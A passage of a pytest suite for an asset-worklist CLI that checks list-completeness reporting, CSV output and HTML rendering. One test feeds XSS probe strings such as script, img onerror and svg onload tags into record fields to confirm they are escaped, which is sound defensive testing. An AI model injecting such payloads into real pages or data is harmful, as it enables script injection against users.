          (out["mixedLabelForms"]["emailLike"], out["mixedLabelForms"]["other"], out["groupCount"]), (1, 1, 3))

    out = run(m, capsys, "--exposure", "kev", "--by", "Team_Owner_SmartLabel")
    check("the user can group by the label themself", [(x["group"], x["records"]) for x in out["groups"]],
          [("Platform", 2), (None, 3)])
    check("a custom key says nothing about HR", "ownerSource" in out, False)

    out = run(m, capsys, "--exposure", "kev", "--by", "owner")
    check("a value shaped like a command is flagged as data", [s["looksLike"] for s in out["suspiciousValues"]
                                                               if s["field"] in ("group", "Owner_Name")],
          [["command"], ["command"]])
    env = run(m, capsys, "--exposure", "kev", "--by", "owner", "--json-out", str(tmp_path / "s.json"))
    with open(str(tmp_path / "s.json"), encoding="utf-8") as f:
        check("the flag is in the file and in what is printed beside it",
              (len(json.load(f)["suspiciousValues"]), len(env["suspiciousValues"])), (2, 2))


# --- Review of phase 1. Each test below failed against the code as first built.


class _StaleCount(_FakeCmdb):
    """A stack whose count of the exposure is two under what a read of the same query returns."""

    def call(self, method, endpoint, body=None, retries=1):
        r = super().call(method, endpoint, body, retries)
        if body["paging"]["page"] == 99999 and len(body["query"]) == 1:
            r["totalRecords"] -= 2
        return r


def csv_rows(path):
    with open(str(path), encoding="utf-8-sig", newline="") as f:
        return list(csv.reader(f))


def test_a_few_scored_records_are_read_by_their_score(m, monkeypatch, capsys):
    """The ten records the read missed are among fifty with a score; the other 250 have none. The
    repair's one page has to ask for the scored ones: page 0 of the exposure is a hundred others."""
    recs = overlapping_fleet(owners=60)
    for r in recs[:250]:
        del r["Risk_Score"]
    api = world(m, monkeypatch, recs, overlap=5)
    out = run(m, capsys, "--exposure", "kev", "--by", "owner")
    check("ten short, repaired by score", (out["repair"]["recordsShort"], out["repair"]["methods"]),
          (10, ["scoreSlices"]))
    check("all ten came back, and the list is whole",
          (out["repair"]["recovered"], out["read"], out["complete"]), (10, 300, True))
    repairs = [b for b in record_pages(api) if len(b["query"]) > 1]
    check("the repair's page asks for records that have a score",
          [[(c["searchFieldName"], c["operator"]) for g in b["query"][1:] for c in g] for b in repairs],
          [[("Risk_Score", "exists")]])


def test_more_records_read_than_counted_is_its_own_answer(m, monkeypatch, capsys, tmp_path):
    """Twelve distinct records against a count of ten. Nothing is known to be missing, so "N could
    not be read" is the wrong sentence, and "0 of 10 could not be read" is not a sentence at all."""
    world(m, monkeypatch, small_fleet(), cls=_StaleCount)
    path = tmp_path / "over.csv"
    env = run(m, capsys, "--exposure", "kev", "--format", "csv", "--out", str(path))
    check("twelve read where ten were counted", (env["matched"], env["read"], env.get("recordsOverCount")), (10, 12, 2))
    check("not whole, and not short either",
          (env["complete"], env.get("completeUnverified"), env["recordsNotRead"]), (False, True, 0))
    reason = env["completeReason"]
    check("the reason is the disagreement", ("12 records" in reason, "counted 10" in reason), (True, True))
    check("...not records that could not be read", ("could not be read" in reason, "twice" in reason), (False, False))
    check("and every row of the file says the same",
          {r[3] for r in csv_rows(path)[1:]}, {"unverified (12 records read, 10 counted)"})


def test_a_repair_read_that_fails_is_recorded(m, monkeypatch, capsys):
    """A repair page that raised used to become an empty page, and the short list blamed overlap."""
    api = world(m, monkeypatch, overlapping_fleet(), overlap=5)
    api.fail = lambda b: b["paging"]["page"] != 99999 and len(b["query"]) > 1
    out = run(m, capsys, "--exposure", "kev")
    check("still ten short", (out["complete"], out["recordsNotRead"]), (False, 10))
    check("the repair says a read failed, and with what",
          (out["repair"].get("pagesFailed"), "HTTP 500" in out["repair"].get("pageError", "")), (1, True))
    check("and so does the reason", "repair's reads failed" in out["completeReason"], True)


def test_nothing_matching_writes_a_header_not_an_empty_file(m, monkeypatch, capsys, tmp_path):
    """The file is written even when nothing matches, because an earlier run's list may be sitting
    at that path. It has to say what it is: the header, and no rows."""
    world(m, monkeypatch, small_fleet())
    full = tmp_path / "full.csv"
    run(m, capsys, "--exposure", "kev", "--format", "csv", "--out", str(full))

    world(m, monkeypatch, [asset(i, dept="Finance", kev=0) for i in range(5)])
    path = tmp_path / "none.csv"
    path.write_text("group,Asset_Name\nFinance,host-from-an-earlier-run\n", encoding="utf-8")
    env = run(m, capsys, "--exposure", "kev", "--format", "csv", "--out", str(path))
    check("nothing matches, which is a whole answer", (env["matched"], env["complete"], env["rowsWritten"]), (0, True, 0))
    rows = csv_rows(path)
    check("the earlier list is gone, and a header stands in its place",
          (len(rows), rows[0][:4]), (1, ["group", "group_records", "matched_records", "list_complete"]))
    check("the same header a list with rows has", rows[0], csv_rows(full)[0])


def test_a_refused_json_out_names_its_own_flag(m, monkeypatch, capsys, tmp_path):
    world(m, monkeypatch, small_fleet())
    (tmp_path / "dir.json").mkdir()
    for target in (str(tmp_path / "wl.txt"), str(tmp_path / "dir.json"), str(tmp_path / "nowhere" / "wl.json")):
        monkeypatch.setattr(sys, "argv", ["meridian.py", "worklist", "--exposure", "kev", "--json-out", target])
        capsys.readouterr()
        with pytest.raises(SystemExit):
            m.main()
        err = capsys.readouterr().err
        check("refused %s under its own flag" % os.path.basename(target),
              ("--json-out" in err, "--out" in err), (True, False))

    skill = tmp_path / "skill"
    skill.mkdir()
    monkeypatch.setattr(m, "INSTALL_REAL", os.path.realpath(str(skill)))
    monkeypatch.setattr(m, "INSTALL_DIR", str(skill))
    monkeypatch.setattr(sys, "argv", ["meridian.py", "worklist", "--exposure", "kev", "--json-out",
                                      str(skill / "wl.json")])
    capsys.readouterr()
    m.main()
    err = capsys.readouterr().err
    check("the skill-folder warning names it too",
          ("inside the skill folder" in err, "--json-out" in err, "--out" in err), (True, True, False))


# --- Second review, 2026-11-30. Each test below failed against the code as it stood after the first.


class _ShortPage(_FakeCmdb):
    """A stack whose second page of the first read comes back three records short, with no record
    on two pages: a short read that overlap did not cause."""

    def call(self, method, endpoint, body=None, retries=1):
        r = super().call(method, endpoint, body, retries)
        if body["paging"] == {"page": 1, "recordsPerPage": 100} and len(body["query"]) == 1:
            r["data"] = r["data"][:-3]
        return r


def test_out_alone_writes_the_spreadsheet(m, monkeypatch, capsys, tmp_path):
    """`--out wl.csv` with no `--format csv` printed every row and wrote nothing, so the names went
    into the conversation and an earlier run's list stayed at that path."""
    world(m, monkeypatch, small_fleet())
    path = tmp_path / "wl.csv"
    path.write_text("group,Asset_Name\nFinance,host-from-an-earlier-run\n", encoding="utf-8")
    env = run(m, capsys, "--exposure", "kev", "--out", str(path))
    check("the rows are not printed", ("rows" in env, env.get("rowsWritten")), (False, 12))
    check("the envelope names the file", env.get("csv"), os.path.abspath(str(path)))
    rows = csv_rows(path)
    check("the file is this run's list", (len(rows), rows[0][:4], "host-from-an-earlier-run" in str(rows)),
          (13, ["group", "group_records", "matched_records", "list_complete"], False))


def test_an_answer_with_no_list_says_the_named_file_was_not_written(m, monkeypatch, capsys, tmp_path):
    """Over the ceiling, an unusable key and --count-only build no list, so no file is written. The
    file named may hold an earlier run's list, and nothing said it was not this answer."""
    old_csv, old_json, fresh = tmp_path / "wl.csv", tmp_path / "wl.json", tmp_path / "new.csv"
    earlier = "group,Asset_Name\nFinance,host-from-an-earlier-run\n"

    def stale():
        old_csv.write_text(earlier, encoding="utf-8")
        old_json.write_text('{"generated": "worklist", "rows": []}', encoding="utf-8")

    stale()
    world(m, monkeypatch, small_fleet())
    monkeypatch.setattr(m, "LIST_MAX_RECORDS", 5)
    out = run(m, capsys, "--exposure", "kev", "--format", "csv", "--out", str(old_csv), "--json-out", str(old_json))
    both = sorted(os.path.abspath(str(p)) for p in (old_csv, old_json))
    check("over the ceiling: both files are named as not written", (out["overCeiling"], sorted(out["filesNotWritten"])),
          (True, both))
    check("...and as left over from an earlier run", sorted(out["staleFiles"]), both)
    check("...in words", "earlier run" in out["filesNotWrittenNote"], True)
    check("the earlier files were not touched", (old_csv.read_text(encoding="utf-8"), "csv" in out, "jsonOut" in out),
          (earlier, False, False))

    monkeypatch.setattr(m, "LIST_MAX_RECORDS", 5000)
    world(m, monkeypatch, [asset(i, dept="Finance", owner="user%02d" % i) for i in range(6)])
    out = run(m, capsys, "--exposure", "kev", "--by", "manager", "--out", str(old_csv))
    check("an unusable key says it too", (out["keyUnusable"], out["filesNotWritten"], out["staleFiles"]),
          (True, [os.path.abspath(str(old_csv))], [os.path.abspath(str(old_csv))]))

    world(m, monkeypatch, small_fleet())
    out = run(m, capsys, "--exposure", "kev", "--count-only", "--out", str(fresh))
    check("--count-only: not written, and nothing stale where no file was",
          (out["filesNotWritten"], "staleFiles" in out, fresh.exists()), ([os.path.abspath(str(fresh))], False, False))
    out = run(m, capsys, "--exposure", "kev", "--count-only")
    check("with no file named there is nothing to say", "filesNotWritten" in out, False)


def test_a_yes_no_label_is_not_an_owner(m, monkeypatch, capsys):
    """A Binary label with "owner" in its name was offered as an ownership field and counted with
    `exists`, so a record where it is false counted as carrying an owner."""
    flag = {"name": "Has Owner", "field": "Online_Compute_SmartLabel", "table": "asset", "type": "Binary",
            "purpose": "", "queryable": True}
    team = {"name": "Team Owner", "field": "Team_Owner_SmartLabel", "table": "asset", "type": "String",
            "purpose": "", "queryable": True}
    recs = [asset(0, owner="user00"), asset(1, Online_Compute_SmartLabel=False),
            asset(2, Online_Compute_SmartLabel=False, Team_Owner_SmartLabel="Platform")]
    api = world(m, monkeypatch, recs, labels=(flag, team))
    out = run(m, capsys, "--exposure", "kev", "--by", "owner")
    check("only the label that can name an owner is offered",
          (out["candidateOwnerFields"]["fields"], out["candidateOwnerFields"]["notReportedCarryingOne"]),
          (["Team_Owner_SmartLabel"], 1))
    check("the yes/no label is never asked about",
          [c for b in api.calls for g in b["query"] for c in g if c["searchFieldName"] == "Online_Compute_SmartLabel"], [])
    world(m, monkeypatch, recs, labels=(flag,))
    check("with only a yes/no label there is no hint",
          "candidateOwnerFields" in run(m, capsys, "--exposure", "kev", "--by", "owner"), False)


def test_a_failed_empty_count_does_not_stop_the_repair(m, monkeypatch, capsys):
    """The ten records the read missed have no department, and the count of records without one
    failed. The no-owner side was then never looked at, though cutting the whole set by score needs
    no such count."""
    api = world(m, monkeypatch, overlapping_fleet(tail_dept=None, tail_size=40), overlap=5)
    api.fail = lambda b: any(c["operator"] == "empty" and c["searchFieldName"] == "Owner_Department"
                             for g in b["query"] for c in g)
    out = run(m, capsys, "--exposure", "kev")
    check("the count failed, and that is still said", (out["keyCoverage"]["Owner_Department"]["without"],
                                                       out["notReportedUnverified"]), (None, True))
    check("the records came back anyway, by score", (out["repair"]["recovered"], out["repair"]["methods"]),
          (10, ["groupCounts", "scoreSlices"]))
    check("and the list is whole by the count of the exposure", (out["read"], out["complete"]), (300, True))
    check("the no-owner group still claims no count of its own", "counted" in groups_of(out)[None], False)


def test_a_short_list_says_why_it_is_short(m, monkeypatch, capsys):
    """The reason always said the stack had returned records twice, whatever had happened."""
    world(m, monkeypatch, [asset(i, dept="D%02d" % (i % 60), owner="user%02d" % (i % 70), score=7)
                           for i in range(250)], cls=_ShortPage)
    with monkeypatch.context() as no_budget:
        no_budget.setattr(m, "WORKLIST_REPAIR_CALLS", 0)
        no_budget.setattr(m, "WORKLIST_REPAIR_PER_PAGE", 0)
        out = run(m, capsys, "--exposure", "kev", "--by", "owner")
    reason = out["completeReason"]
    check("three short, nothing returned twice, and the repair had no calls",
          (out["recordsNotRead"], out["duplicateRows"], out["repair"].get("outOfBudget")), (3, 0, True))
    check("so overlap is not blamed", ("3 of 250" in reason, "twice" in reason), (True, False))
    check("and the reason says the repair ran out of calls", "call budget" in reason, True)

    world(m, monkeypatch, overlapping_fleet(owners=60), overlap=5, cls=_NoUpperBound)
    reason = run(m, capsys, "--exposure", "kev", "--by", "owner")["completeReason"]
    check("records returned twice are still named when they were", "twice" in reason, True)
    check("and a repair that stopped says what stopped it", "did not divide" in reason, True)


def test_the_narrowing_commands_keep_the_filter(m, monkeypatch, capsys):
    """Over the ceiling, two of the three suggested commands dropped the user's own --where, so
    running one as written listed a wider population than was asked about."""
    import shlex
    recs = small_fleet()
    for r in recs:
        r["OS"] = "Windows 11"
    world(m, monkeypatch, recs)
    monkeypatch.setattr(m, "LIST_MAX_RECORDS", 5)
    out = run(m, capsys, "--exposure", "kev", "--by", "manager", "--where", "OS match String Windows")
    check("three ways to narrow", (out["overCeiling"], len(out["narrow"])), (True, 3))
    check("every one keeps the filter", ['--where "OS match String Windows"' in n for n in out["narrow"]], [True] * 3)
    for n in out["narrow"]:
        a = m.build_parser().parse_args(shlex.split(n.replace("<one value>", "X")))
        check("and parses: %s" % n.split(" --")[0], "OS match String Windows" in a.where, True)
    capsys.readouterr()


def test_a_multi_valued_asset_type_does_not_stop_the_list(m, monkeypatch, capsys):
    """The no-owner group is tallied by asset type. A record holding a list there ended the run
    with "unhashable type", and no list at all."""
    recs = [asset(0, dept="Finance"), asset(1), asset(2), asset(3)]
    recs[1]["Lucidum_Asset_Type"] = ["Server", "VM"]
    del recs[3]["Lucidum_Asset_Type"]
    world(m, monkeypatch, recs)
    g = groups_of(run(m, capsys, "--exposure", "kev"))[None]
    check("the list is built, and the tally says what each record held",
          (g["records"], g["byAssetType"]),
          (3, [{"assetType": None, "records": 1}, {"assetType": "Server; VM", "records": 1},
               {"assetType": "Workstation", "records": 1}]))


# --- Phase 2: the worklist as a page. `report` refused a worklist file until it had this layout,
# --- so each test below failed against the code before it.


def page_of(m, capsys, tmp_path, src, name="wl.html", detail=False):
    """Render a worklist file through `report`: (what it printed, the page after its stylesheet)."""
    out = str(tmp_path / name)
    a = m.build_parser().parse_args(["report", "--input", str(src), "--html", "--out", out]
                                    + (["--detail"] if detail else []))
    capsys.readouterr()
    a.func(a)
    printed = json.loads(capsys.readouterr().out)
    with open(out, encoding="utf-8") as f:
        html = f.read()
    return printed, html[html.index("</style>"):]


def sections(page):
    """Each group's section, keyed by the name its heading prints."""
    found = re.findall(r"<section class='wl-group'>(.*?)</section>", page, re.S)
    return {re.search(r"<span class='v'>(.*?)</span>", s, re.S).group(1): s for s in found}


def record_cells(section):
    """The cells of each record's own row, as text."""
    return [[re.sub(r"<[^>]+>", "", c) for c in re.findall(r"<td[^>]*>(.*?)</td>", row, re.S)]
            for row in re.findall(r"<tr class='wl-rec'>(.*?)</tr>", section, re.S)]


def table_after(page, label):
    """The rows of the summary table under a section label, as lists of cell text."""
    table = page[page.index(label):]
    table = table[:table.index("</table>")]
    return [[re.sub(r"<[^>]+>", "", c) for c in re.findall(r"<td>(.*?)</td>", row, re.S)]
            for row in re.findall(r"<tr>(.*?)</tr>", table, re.S)][1:]


def cards(page):
    return dict((label, re.sub(r"<[^>]+>", "", n)) for n, label in
                re.findall(r"<div class='n'>(.*?)</div><div class='l'>(.*?)</div>", page, re.S))


def save(tmp_path, name, payload):
    path = tmp_path / name
    path.write_text(json.dumps(payload), encoding="utf-8")
    return path


def test_report_draws_a_whole_worklist(m, monkeypatch, capsys, tmp_path):
    """One section per group, each saying how many records it holds out of how many matched and
    that the list was whole, so a page split off by hand still says what it is part of."""
    world(m, monkeypatch, small_fleet())
    src = tmp_path / "wl.json"
    run(m, capsys, "--exposure", "kev", "--json-out", str(src))
    printed, page = page_of(m, capsys, tmp_path, src)
    by_name = sections(page)

    check("one section per group, Not reported last and never merged with the source's own words",
          list(by_name), ["Finance", "Legal", "Not reported (as written by the source)", "Not reported"])
    check("each heading says its size out of the matched total",
          [re.search(r"<span class='sub'>(.*?)</span>", s).group(1) for s in by_name.values()],
          ["4 of 12 matching records", "2 of 12 matching records", "1 of 12 matching records",
           "5 of 12 matching records"])
    check("each section says what list it is part of, that it was whole, and as of when",
          [("known-exploited" in s, "List complete: yes." in s, "Data as of 2026-01-01" in s) for s in by_name.values()],
          [(True, True, True)] * 4)
    check("every record is on the page, in its group", [len(record_cells(s)) for s in by_name.values()], [4, 2, 1, 5])
    check("inside a group: highest risk first", [r[1] for r in record_cells(by_name["Finance"])],
          ["host-0001", "host-0000", "host-0003", "host-0002"])
    check("under the title: whole, and no warning anywhere",
          ("This list is whole." in page, "callout unstable" in page, "may be missing" in page), (True, False, False))
    check("the cards", cards(page), {"records match": "12", "records in this list": "12", "not reported": "5",
                                    "is the list whole": "Whole"})
    check("the group table says each group's size out of the matched total",
          table_after(page, "Groups, largest first"),
          [["1", "Finance", "4", "12", "yes"], ["2", "Legal", "2", "12", "yes"],
           ["3", "Not reported (as written by the source)", "1", "12", "yes"], ["4", "Not reported", "5", "12", "yes"]])
    check("the arithmetic is on the page", table_after(page, "How it adds up")[:4],
          [["Matching records, by the stack's exact count", "12"], ["Records in this list", "12"],
           ["&hellip;in a group", "7"], ["&hellip;in &ldquo;Not reported&rdquo; (no Owner_Department)", "5"]])
    absent = by_name["Not reported"]
    check("Not reported says what it holds, by asset type", table_after(absent, "What they are"), [["Workstation", "5"]])
    check("...and its own count, and that nobody was assigned",
          ("count of matching records with none is 3" in absent, "assigns them an owner" in absent), (True, True))
    check("the key's counts disagreeing with the rows is on the page",
          "counts 9 matching records with a <code>Owner_Department</code> and 3 without; the rows hold 7 and 5" in page, True)
    check("a placeholder a source wrote is named", "placeholder text a source wrote" in page
          and "<code>Not reported</code>" in page, True)
    check("rows are records, and where the owner fields come from",
          ("one machine can be on the list more than once" in page, "An HR system feeds this stack" in page), (True, True))
    check("the masthead carries the data-currency line", "class='meta currency'>Data as of 2026-01-01" in page, True)
    check("what is printed beside the file says the list in it is whole, and that a record is one row",
          (printed["worklist"]["listInReport"], printed["worklist"]["complete"], printed["worklist"]["matched"],
           printed["worklist"]["detail"]), (True, True, 12, False))

    with pytest.raises(SystemExit):
        m.build_parser().parse_args(["worklist", "--help"])
    check("the verb's help says the file can be drawn", "report --input" in " ".join(capsys.readouterr().out.split()), True)


def test_a_short_worklist_is_short_on_the_page(m, monkeypatch, capsys, tmp_path):
    """Five records could not be read. The page says so under the title, on the cards, in the group
    table and on every group, in the words the spreadsheet's rows carry."""
    world(m, monkeypatch, tied_fleet(), overlap=5)
    src = tmp_path / "short.json"
    run(m, capsys, "--exposure", "kev", "--by", "owner", "--json-out", str(src), "--out", str(tmp_path / "short.csv"))
    printed, page = page_of(m, capsys, tmp_path, src)
    by_name = sections(page)

    check("under the title: not whole, with the reason and what not to do with it",
          ("<strong>This list is not whole.</strong> 5 of 300 matching records could not be read." in page,
           "Do not hand it over as the complete list." in page, "This list is whole." in page), (True, True, False))
    check("the cards say short, by how many", (cards(page)["is the list whole"], cards(page)["records in this list"]),
          ("Short by 5", "295"))
    check("...and are drawn as a warning", page.count("<div class='stat crit'>"), 2)
    check("sixty groups, and every one says it may be missing records",
          (len(by_name), sum("This group may be missing records." in s for s in by_name.values())), (60, 60))
    check("every heading says at least", {re.search(r"<span class='sub'>(.*?)</span>", s).group(1)[:9]
                                          for s in by_name.values()}, {"at least "})
    csv_state = {r[3] for r in csv_rows(tmp_path / "short.csv")[1:]}
    check("every section carries the words every row of the spreadsheet carries",
          (csv_state, sum("List complete: %s." % next(iter(csv_state)) in s for s in by_name.values())),
          ({"no (5 of 300 matching records not read)"}, 60))
    check("no group in the table claims to be whole", {r[4][:12] for r in table_after(page, "Groups, largest first")},
          {"no: at least"})
    # A table's header is repeated on every page it runs to, and the group's banner is not.
    runs = [re.search(r"<tr class='wl-run'><th colspan='\d+'>(.*?)</th></tr>", s).group(1) for s in by_name.values()]
    check("the header that repeats on every page of a group names it, its size and that the list is short",
          (runs[0].split(" &middot; ")[0] in by_name, {r.split(" &middot; ", 1)[1][:9] for r in runs},
           {r.rsplit(" &middot; ", 1)[1] for r in runs}),
          (True, {"at least "}, {"list complete: no (5 of 300 matching records not read)"}))
    check("the records not read are in the arithmetic", ["Matching records not read", "5"] in table_after(page, "How it adds up"),
          True)
    check("the repair is described", "came back 10 short" in page and "5 could not be reached" in page, True)
    check("what is printed beside the file says the list in it is short",
          (printed["worklist"]["complete"], printed["worklist"]["recordsNotRead"], printed["worklist"]["read"]),
          (False, 5, 295))

    # Few groups: each was compared with its own count, so only the short one is drawn as short.
    recs = tied_fleet(owners=6)
    world(m, monkeypatch, recs, overlap=5)
    run(m, capsys, "--exposure", "kev", "--json-out", str(src))
    _, page = page_of(m, capsys, tmp_path, src)
    by_name = sections(page)
    check("the short group says how many of its own count it holds",
          re.search(r"<span class='sub'>(.*?)</span>", by_name["Tie Team"]).group(1),
          "195 of the 200 records the stack counts in this group")
    check("...and carries the warning", "This group may be missing records." in by_name["Tie Team"], True)
    check("a group shown whole by its own count says that, and carries no warning",
          ("compared with the stack's own count of it (100) and is whole" in by_name["Engineering"],
           "callout unstable" in by_name["Engineering"]), (True, False))
    check("...while still saying the list is not", "List complete: no (5 of 300 matching records not read)." in
          by_name["Engineering"], True)
    check("the group table tells the two apart", [r[4] for r in table_after(page, "Groups, largest first")],
          ["no: 5 missing", "yes, by its own count"])


def test_a_list_not_shown_to_be_whole_is_not_drawn_as_whole(m, monkeypatch, capsys, tmp_path):
    """Every record read, and still not proven: a rebuild during the read, a stamp that could not
    be read, records with no id, more records than the count. None of them is drawn as whole, and
    none is drawn as short either, because nothing is known to be missing."""
    src = tmp_path / "wl.json"

    def drawn():
        run(m, capsys, "--exposure", "kev", "--json-out", str(src))
        return page_of(m, capsys, tmp_path, src)

    world(m, monkeypatch, small_fleet())
    monkeypatch.setattr(m, "ldg_rebuild", lambda: {t: {"unknown": "HTTP 403"} for t in ("asset", "user")})
    printed, page = drawn()
    check("an unreadable stamp: not shown to be whole",
          ("<strong>This list is not shown to be whole.</strong>" in page, "This list is whole." in page,
           cards(page)["is the list whole"]), (True, False, "Not verified"))
    check("...and not called short", ("Short by" in page, "This list is not whole." in page), (False, False))
    check("every group says not verified", {r[4] for r in table_after(page, "Groups, largest first")}, {"not verified"})
    check("the currency line says it could not be confirmed, in the masthead and on every group",
          page.count("Data currency could not be confirmed"), 1 + 4)
    check("printed beside the file", (printed["worklist"]["complete"], printed["worklist"].get("completeUnverified")),
          (False, True))

    monkeypatch.setattr(m, "ldg_rebuild", lambda: dict(STAMP))
    world(m, monkeypatch, small_fleet(), cls=_StaleCount)
    _, page = drawn()
    check("more records than the count: its own line, and not verified",
          (["Records read beyond the count", "2"] in table_after(page, "How it adds up"),
           cards(page)["is the list whole"], "12 records were read where the stack counted 10" in page),
          (True, "Not verified", True))

    world(m, monkeypatch, [asset(i, dept="Finance", ident=False) for i in range(8)])
    _, page = drawn()
    check("records with no id: not verified, and it says why",
          (cards(page)["is the list whole"], "carry no `_id`" in page, "This list is whole." in page),
          ("Not verified", True, False))

    full = json.loads(src.read_text(encoding="utf-8"))
    for k in ("complete", "completeReason", "noRecordIds"):
        full.pop(k, None)
    _, page = page_of(m, capsys, tmp_path, save(tmp_path, "old.json", full))
    check("a file that does not say is never drawn as whole",
          ("This list is whole." in page, "does not record whether it is" in page,
           "List complete: not recorded in this input." in page), (False, True, True))


def test_no_absence_is_drawn_as_a_value_on_the_page(m, monkeypatch, capsys, tmp_path):
    """An absent value is the words "Not reported", and a count that could not be made is "could not
    be counted". Never a zero, a blank or the word None: the rendered cells are what is checked."""
    recs = small_fleet()
    del recs[0]["Risk_Level"]
    recs[5]["Lucidum_Asset_Type"] = ["Server", "VM"]
    for r in recs[6:9]:
        del r["Owner_Name"], r["Owner_Manager"]
    del recs[7]["Lucidum_Asset_Type"]
    del recs[8]["KEV"]
    api = world(m, monkeypatch, recs)
    api.fail = lambda b: any(c["operator"] == "empty" and c["searchFieldName"] == "Owner_Department"
                             for g in b["query"] for c in g)
    src = tmp_path / "wl.json"
    run(m, capsys, "--exposure", "kev", "--json-out", str(src))
    _, page = page_of(m, capsys, tmp_path, src)
    by_name = sections(page)
    rows = {r[1]: r for s in by_name.values() for r in record_cells(s)}
    head = [re.sub(r"<[^>]+>", "", h) for h in re.findall(
        r"<th[^>]*>(.*?)</th>", re.search(r"<tr><th class='rank'>.*?</tr>", by_name["Finance"], re.S).group(0))]

    check("the columns", head, ["#", "Asset", "Owner", "Manager", "Type", "OS", "Risk level", "Risk score",
                                "KEVs", "Known-exploited CVEs"])
    check("no cell of any record is blank, None or null",
          [(name, head[i]) for name, r in rows.items() for i, c in enumerate(r) if c.strip() in ("", "None", "null")], [])
    check("a missing score is the words, never a zero", rows["host-0002"][head.index("Risk score")], NOT_REPORTED)
    check("a missing risk level is the words, and is not drawn as a low one",
          (rows["host-0000"][head.index("Risk level")], "s-low" in by_name["Finance"]), (NOT_REPORTED, False))
    check("a missing owner, manager and CVE list are the words",
          (rows["host-0008"][head.index("Owner")], rows["host-0008"][head.index("Manager")],
           rows["host-0008"][head.index("Known-exploited CVEs")]), (NOT_REPORTED,) * 3)
    check("an OS no source reported is the words", {r[head.index("OS")] for r in rows.values()}, {NOT_REPORTED})
    check("a multi-valued type is joined, not printed as a list", rows["host-0005"][head.index("Type")], "Server; VM")
    check("the tally by asset type names the records with no type",
          sorted(table_after(by_name["Not reported"], "What they are")), [["Not reported", "1"], ["Workstation", "4"]])
    check("a count that failed is not a zero",
          table_after(page, "How many matching records carry each owner field")[0],
          ["Owner_Department", "9", "could not be counted"])
    check("...and a count that was not asked for says so", table_after(page, "How many matching records carry each owner field")[1][2],
          "not counted")
    check("the size of Not reported is said to be unchecked", "comes from the rows alone and was not checked" in page, True)
    check("...and it claims no count of its own", "count of matching records with none" in by_name["Not reported"], False)
    check("no stat card is empty", re.findall(r"<div class='n'>\s*</div>", page), [])

    full = json.loads(src.read_text(encoding="utf-8"))
    for k in ("read", "notReported", "grouped"):
        del full[k]
    full["groups"][0].pop("records")
    _, page = page_of(m, capsys, tmp_path, save(tmp_path, "holes.json", full))
    check("a count the file does not hold is words on its card", cards(page)["records in this list"], "could not be counted")
    check("...and in the arithmetic", table_after(page, "How it adds up")[1:4],
          [["Records in this list", "could not be counted"], ["&hellip;in a group", "could not be counted"],
           ["&hellip;in &ldquo;Not reported&rdquo; (no Owner_Department)", "could not be counted"]])
    check("...and in the group table", table_after(page, "Groups, largest first")[0][2], "not stated")
    check("nowhere on the page is the word None or a bare null", re.findall(r">\s*(?:None|null)\s*<", page), [])


HOSTILE = "<script>alert(1)</script>"


def poisoned(v, numbers=False):
    """`v` with the hostile string on the end of every string in it, and in place of every number."""
    if isinstance(v, dict):
        return {k: (x if k == "generated" else poisoned(x, numbers)) for k, x in v.items()}
    if isinstance(v, list):
        return [poisoned(x, numbers) for x in v]
    if isinstance(v, str):
        return v + HOSTILE
    if numbers and isinstance(v, (int, float)) and not isinstance(v, bool):
        return HOSTILE
    return v


def test_every_value_on_the_page_is_escaped(m, monkeypatch, capsys, tmp_path):
    """Group names, asset names and findings are the customer's text, and `report` draws whatever
    file it is handed. Nothing in one reaches the page as markup."""
    recs = small_fleet()
    recs[0].update(Owner_Department="<img src=x onerror=alert(1)>", OS="Windows XP <b>SP3</b>",
                   Owner_Name="\"><script>alert(2)</script>", KEV=["CVE-1<i>", "CVE-2"])
    recs[1]["Asset_Name"] = "host<svg/onload=alert(3)>"
    recs[9]["Lucidum_Asset_Type"] = "<u>Server</u>"
    world(m, monkeypatch, recs)
    src = tmp_path / "wl.json"
    run(m, capsys, "--exposure", "kev", "--where", "OS match String <b>SP3</b>", "--json-out", str(src))
    _, page = page_of(m, capsys, tmp_path, src)
    check("the filter that was typed is text on the page",
          ("<code>OS match String &lt;b&gt;SP3&lt;/b&gt;</code>" in page, "<b>SP3" in page), (True, False))
    run(m, capsys, "--exposure", "kev", "--json-out", str(src))
    _, compact = page_of(m, capsys, tmp_path, src)
    _, page = page_of(m, capsys, tmp_path, src, detail=True)
    check("no tag from a record reaches the page with one row a record",
          (re.findall(r"<(?:img|script|b|i|u)\b", compact), "<svg/onload" in compact), ([], False))
    check("no tag from a record reaches the page",
          (re.findall(r"<(?:img|script|b|i|u)\b", page), "<svg/onload" in page), ([], False))
    check("...and each is there as text",
          ("&lt;img src=x onerror=alert(1)&gt;" in page, "host&lt;svg/onload=alert(3)&gt;" in page,
           "CVE-1&lt;i&gt;" in page, "&lt;u&gt;Server&lt;/u&gt;" in page), (True,) * 4)
    check("a finding that quotes the record is escaped too",
          "end-of-life operating system (Windows XP &lt;b&gt;SP3&lt;/b&gt;)" in page, True)

    full = json.loads(src.read_text(encoding="utf-8"))
    full.update(mixedLabelForms={"emailLike": 1, "other": 2, "note": "two forms"},
                candidateOwnerFields={"fields": ["Team_Owner_SmartLabel"], "notReportedCarryingOne": 2, "note": "labels"},
                repair={"recordsShort": 3, "recovered": 3, "methods": ["groupCounts"], "unreachable": 1, "pagesFailed": 1},
                suspiciousValues=[{"row": 0, "field": "group", "looksLike": ["markup"]}], duplicateRows=3,
                recordsOverCount=2, notReportedUnverified=True, recordsNotRead=5,
                completeReason="5 of 12 matching records could not be read.")
    for numbers in (False, True):
        bad = poisoned(full, numbers)
        for r in bad["rows"]:
            r[HOSTILE] = "a column named by the customer"
        bad["keyCoverage"][HOSTILE] = {"with": 1}
        short = {k: v for k, v in bad.items() if k != "recordsOverCount"}
        for name, payload in (("whole", dict(bad, complete=True)), ("not verified", dict(bad, complete=False)),
                              ("short", dict(short, complete=False))):
            _, compact = page_of(m, capsys, tmp_path, save(tmp_path, "bad.json", payload))
            check("a file of hostile strings draws no tag with one row a record (numbers=%s, %s)" % (numbers, name),
                  ("<script" in compact, compact.count("&lt;script&gt;") > 40), (False, True))
            _, page = page_of(m, capsys, tmp_path, save(tmp_path, "bad.json", payload), detail=True)
            check("a file of hostile strings draws no tag (numbers=%s, %s)" % (numbers, name),
                  ("<script" in page, page.count("&lt;script&gt;") > 40), (False, True))
            if name != "whole":
                check("...and its reason for not being whole is text (%s)" % name,
                      "could not be read.&lt;script&gt;" in page, True)
        for shape in ({"overCeiling": True, "ceiling": 5, "note": "why", "narrow": ["worklist --exposure kev"]},
